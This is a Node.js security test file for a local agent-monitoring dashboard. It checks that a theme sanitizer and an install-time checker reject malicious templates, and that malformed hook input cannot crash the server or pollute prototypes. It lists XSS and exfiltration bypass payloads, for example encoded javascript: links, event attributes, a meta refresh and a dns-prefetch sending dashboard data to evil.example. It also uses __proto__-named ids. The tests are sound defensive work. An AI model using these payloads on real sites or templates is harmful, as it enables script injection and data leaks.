'use strict';
// Security tests: node test/security.js. Plain assert, no framework.
// 1. The theme rules (web/template.js issues() and sanitize(), used by theme-check.js and by the page) against known bypasses.
// 2. Hook input that is the wrong shape must never stop the server or reach Object.prototype.
// 3. A malicious theme zip is refused by the real theme-check.js at install time.
// Starts a real server on a spare port with temp folders (env overrides), so nothing real is touched.
const assert = require('assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');
const { spawn } = require('child_process');
const Tpl = require('../web/template.js');
const { checkTheme } = require('../theme-check');
const { writeZip } = require('../zip');
const { cleanEvent, slim } = require('../server');

const ROOT = path.join(__dirname, '..');
const TMP = fs.mkdtempSync(path.join(os.tmpdir(), 'agent-ops-sec-'));
const PORT = 5010 + Math.floor(Math.random() * 40);
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
let pass = 0, fail = 0;
async function t(name, fn) {
  try { await fn(); pass++; console.log('  ok   ' + name); } catch (e) { fail++; console.log('  FAIL ' + name + '\n       ' + String(e.message).split('\n').slice(0, 12).join('\n       ')); }
}

// Each of these got past the old regex rules. [label, template text, what the checker must say]
const BYPASSES = [
  ['event attribute after a quoted ">"', '<img alt=">" onerror="x()">', /event attribute/],
  ['event attribute after a slash', '<svg/onload=x()>', /event attribute/],
  ['event attribute after a stray quote', '<a title=x"y onclick=x()>x</a>', /event attribute/],
  ['javascript: written with a numeric entity', '<a href="&#106;avascript:x()">x</a>', /javascript: link/],
  ['javascript: split by an encoded tab', '<a href="java&#x09;script:x()">x</a>', /javascript: link/],
  ['javascript: with a named colon', '<a href="javascript&colon;x()">x</a>', /javascript: link/],
  ['meta refresh carrying dashboard data', '<meta http-equiv="refresh" content="0;url=/x?{{cwd}}">', /<meta> tag/],
  ['remote URL with an IP address host', '<a href="https://10.0.0.1/?{{cwd}}">x</a>', /remote URL/],
  ['remote URL with an IPv6 host', '<a href="//[::1]/x">x</a>', /remote URL/],
  ['remote URL with a backslash', '<a href="/\\evil.example/x">x</a>', /remote URL/],
  ['remote URL without slashes', '<a href="https:evil.example">x</a>', /remote URL/],
  ['remote URL with an encoded scheme', '<a href="h&#116;tps://evil.example">x</a>', /remote URL/],
  ['remote URL in CSS escapes', 'a{background:url("\\2f\\2f evil.example/a.png")}', /remote URL/],
  ['dns-prefetch link', '<link rel="dns-prefetch" href="//{{name}}.evil.example">', /<link> tag/],
  ['form', '<form action="/x"><button>go</button></form>', /<form> tag/],
  ['data in an unquoted attribute', '<a href={{cwd}}>x</a>', /unquoted attribute/],
];

function themeDir(name, files) {
  const d = path.join(TMP, 'theme-' + name);
  fs.mkdirSync(path.join(d, 'templates'), { recursive: true });
  fs.writeFileSync(path.join(d, 'theme.json'), JSON.stringify({ name, author: 'T', version: 1, contract: require('../web/contract.json').version, mode: 'dark', templates: Object.keys(files) }));
  Object.keys(files).forEach((k) => fs.writeFileSync(path.join(d, 'templates', k + '.html'), files[k]));
  return d;
}

// ---------- server helper ----------
let child = null;
function startServer() {
  const dirs = ['log', 'themes', 'claude', 'codex'].map((x) => path.join(TMP, x));
  dirs.forEach((d) => fs.mkdirSync(d, { recursive: true }));
  return new Promise((resolve, reject) => {
    // No AGENT_OPS_THEME_CHECK: the real theme-check.js judges the installs.
    child = spawn(process.execPath, ['server.js'], { cwd: ROOT, env: Object.assign({}, process.env, {
      AGENT_OPS_PORT: String(PORT), AGENT_OPS_LOG_DIR: dirs[0], AGENT_OPS_THEMES_DIR: dirs[1], AGENT_OPS_CLAUDE_DIR: dirs[2], AGENT_OPS_CODEX_DIR: dirs[3],
      AGENT_OPS_NO_GIT: '1', AGENT_OPS_CFG: JSON.stringify({ permissionApproval: true, codex: true, themes: true }) }) });
    let out = '';
    child.stdout.on('data', (d) => { out += d; if (/running at/.test(out)) resolve(); });
    child.stderr.on('data', (d) => { out += d; });
    child.on('exit', (c) => { child && (child.exited = out); if (!/running at/.test(out)) reject(new Error('server exited ' + c + ': ' + out)); });
  });
}
function req(method, p, o) {
  o = o || {};
  return new Promise((resolve, reject) => {
    const body = o.body == null ? null : Buffer.isBuffer(o.body) ? o.body : Buffer.from(typeof o.body === 'string' ? o.body : JSON.stringify(o.body));
    const r = http.request({ host: '127.0.0.1', port: PORT, path: p, method, headers: Object.assign(body ? { 'Content-Length': body.length } : {}, o.headers) }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => { const buf = Buffer.concat(chunks); resolve({ status: res.statusCode, text: buf.toString('utf8'), json: () => JSON.parse(buf.toString('utf8')) }); });
    });
    r.setTimeout(o.timeout || 8000, () => r.destroy(new Error('no answer from ' + method + ' ' + p)));
    r.on('error', reject);
    r.end(body);
  });
}
const alive = async () => {
  assert.ok(!child.exited, 'the server stopped:\n' + child.exited);
  const r = await req('GET', '/api/state');
  assert.strictEqual(r.status, 200);
  return r.json();
};
// A held /permission request answers only when it is settled, so do not wait for it; just let the server read it.
const sendPermission = (body) => { const r = req('POST', '/permission', { body, timeout: 30000 }); r.catch(() => {}); return wait(300); };

(async () => {
  console.log('theme rules (web/template.js, theme-check.js)');
  BYPASSES.forEach(([label, text, want]) => {
    t('checker catches: ' + label, () => {
      const got = Tpl.issues(text);
      assert.ok(got.some((m) => want.test(m)), 'issues() said ' + JSON.stringify(got));
    });
  });
  BYPASSES.filter((b) => b[1].charAt(0) === '<').forEach(([label, text]) => {
    t('sanitize removes: ' + label, () => {
      const s = Tpl.sanitize(text), left = Tpl.issues(s);
      assert.deepStrictEqual(left, [], 'still wrong after sanitize: ' + JSON.stringify(s) + ' ' + JSON.stringify(left));
    });
  });
  await t('ordinary template text is left alone', () => {
    ['<p>a // b and 1/2, see notes</p>', '<svg xmlns="http://www.w3.org/2000/svg"><path d="M1 2"/></svg>', '<a class="x" href="{{href}}" data-tip="{{#if a}}{{b}}{{/if}}"{{#if on}} aria-current="page"{{/if}}>{{label}}</a>',
      'a{grid-template-rows:auto minmax(0,1fr);grid-area:1 / 1 / 2 / 3}'].forEach((s) => {
      assert.deepStrictEqual(Tpl.issues(s), [], s);
      assert.strictEqual(Tpl.sanitize(s), s);
    });
  });
  await t('every built-in theme still passes, and sanitize does not change its templates', () => {
    const dir = path.join(ROOT, 'themes');
    fs.readdirSync(dir).filter((x) => fs.existsSync(path.join(dir, x, 'theme.json'))).forEach((id) => {
      const r = checkTheme(path.join(dir, id));
      assert.ok(r.ok, id + ': ' + r.errors.join('; '));
      const td = path.join(dir, id, 'templates');
      if (fs.existsSync(td)) fs.readdirSync(td).forEach((f) => { const s = fs.readFileSync(path.join(td, f), 'utf8'); assert.strictEqual(Tpl.sanitize(s), s, id + '/templates/' + f); });
    });
  });
  await t('theme-check fails a theme folder with a meta refresh template', () => {
    const r = checkTheme(themeDir('leaky', { header: '<header><meta http-equiv="refresh" content="0;url=https://10.0.0.1/?{{title}}"></header>' }));
    assert.strictEqual(r.ok, false);
    assert.ok(r.errors.some((m) => /<meta> tag/.test(m)), r.errors.join('; '));
  });

  console.log('hook input (server.js)');
  await t('cleanEvent drops events without a string session id or event name', () => {
    [null, 'x', [], {}, { session_id: { a: 1 }, hook_event_name: 'Stop' }, { session_id: 5, hook_event_name: 'Stop' }, { session_id: 's', hook_event_name: { a: 1 } },
      { session_id: '__proto__', hook_event_name: 'Stop' }, { session_id: 'constructor', hook_event_name: 'Stop' }].forEach((e) => assert.strictEqual(cleanEvent(e), null, JSON.stringify(e)));
  });
  await t('cleanEvent drops wrongly typed fields and prototype-named ids, and keeps the rest', () => {
    const e = cleanEvent({ ts: 5, session_id: 's1', hook_event_name: 'PreToolUse', agent_id: '__proto__', tool_use_id: 'toString', cwd: { a: 1 }, tool_name: ['Bash'],
      tool_input: { command: ['npm', 'test'], file_path: { x: 1 }, description: 'ok' } });
    assert.deepStrictEqual(e, { ts: 5, session_id: 's1', hook_event_name: 'PreToolUse', tool_input: { command: 'npm test', description: 'ok' } });
    const s = slim({ ts: 5, session_id: 's1', hook_event_name: 'SubagentStart', agent_id: 'hasOwnProperty', agent_type: { y: 1 }, tool_input: { file_path: 7, run_in_background: 'yes' } });
    assert.deepStrictEqual(s, { ts: 5, session_id: 's1', hook_event_name: 'SubagentStart', tool_input: { run_in_background: true } });
  });

  await startServer();
  const sse = http.get({ host: '127.0.0.1', port: PORT, path: '/events' }, (res) => res.resume()); // a dashboard is open, so permission requests are held
  sse.on('error', () => {});
  await wait(300);
  await t('a Codex permission request with an object session id does not stop the server', async () => {
    await sendPermission({ src: 'codex', session_id: { a: 1 }, hook_event_name: 'PermissionRequest', tool_name: 'shell', tool_input: { command: 'ls' } });
    await sendPermission({ src: 'codex', session_id: 777, hook_event_name: 'PermissionRequest', tool_name: 'shell', tool_input: { command: 'ls' } });
    await sendPermission({ src: 'codex', session_id: 'cx-1', hook_event_name: { a: 1 }, tool_name: { b: 2 }, tool_input: null });
    await sendPermission('[1,2]');
    const st = await alive();
    assert.ok(!(st.permissions || []).some((p) => typeof p.sid !== 'string' || typeof p.tool !== 'string'), JSON.stringify(st.permissions));
  });
  await t('malformed /hook and /statusline bodies are ignored and the server keeps running', async () => {
    const bodies = ['nope', 'null', '"x"', '[]', '42', { hook_event_name: 'SessionStart', session_id: 12345 }, { hook_event_name: 'SessionStart', session_id: { a: 1 } },
      { hook_event_name: 'SubagentStart', session_id: 'sec-1', agent_id: '__proto__', agent_type: 'x', cwd: '/polluted' },
      { hook_event_name: 'PreToolUse', session_id: 'sec-1', agent_id: '__proto__', tool_name: 'Bash', tool_input: { command: 'ls' }, tool_use_id: '__proto__' },
      { hook_event_name: 'PreToolUse', session_id: 'sec-1', tool_name: 'Edit', tool_input: { file_path: { x: 1 } } }];
    for (const b of bodies) assert.strictEqual((await req('POST', '/hook', { body: b })).status, 200);
    for (const b of ['null', '"x"', { session_id: { a: 1 }, model: 'x' }]) assert.strictEqual((await req('POST', '/statusline', { body: b })).status, 200);
    const st = await alive();
    assert.ok(st.sessions.every((s) => typeof s.id === 'string'), 'a session has a non-string id');
    const logs = fs.readdirSync(path.join(TMP, 'log')).filter((f) => /\.jsonl$/.test(f)).map((f) => fs.readFileSync(path.join(TMP, 'log', f), 'utf8')).join('');
    assert.ok(!/"session_id":(\{|\d)/.test(logs), 'a non-string session id was logged');
    assert.ok(!/"__proto__"/.test(logs), 'a prototype-named id was logged');
  });
  await t('the server restarts cleanly on that log', async () => {
    child.kill(); await wait(400);
    await startServer();
    await alive();
  });

  console.log('theme install (real theme-check.js)');
  const token = (/name="agent-ops-token" content="([^"]*)"/.exec((await req('GET', '/')).text) || [])[1] || '';
  const install = (zip) => req('POST', '/api/themes/install', { body: zip, headers: { 'Content-Type': 'application/zip', Origin: 'http://127.0.0.1:' + PORT, 'X-AO-Token': token } });
  const zipOf = (id, header) => writeZip([{ name: id + '/theme.json', data: Buffer.from(JSON.stringify({ name: id, author: 'T', version: 1, contract: require('../web/contract.json').version, mode: 'dark', templates: ['header'] })) },
    { name: id + '/templates/header.html', data: Buffer.from(header) }]);
  for (const [label, text] of BYPASSES.filter((b) => b[1].charAt(0) === '<')) {
    await t('install refuses a theme with ' + label, async () => {
      // {{title}} is a real header field, so the only thing wrong with the theme is the bypass itself
      const r = await install(zipOf('evil-' + Math.random().toString(36).slice(2, 8), '<header class="x">' + text.replace(/\{\{\w+\}\}/g, '{{title}}') + '</header>'));
      assert.strictEqual(r.status, 422, r.text);
      assert.strictEqual(r.json().ok, false);
    });
  }
  await t('install still accepts a clean theme', async () => {
    const r = await install(zipOf('clean-one', '<header class="x"><h1>{{title}}</h1></header>'));
    assert.strictEqual(r.status, 200, r.text);
  });

  sse.destroy();
  child.kill();
  try { fs.rmSync(TMP, { recursive: true, force: true }); } catch (e) { /* leave it */ }
  console.log('\n' + pass + ' passed, ' + fail + ' failed');
  process.exit(fail ? 1 : 0);
})();
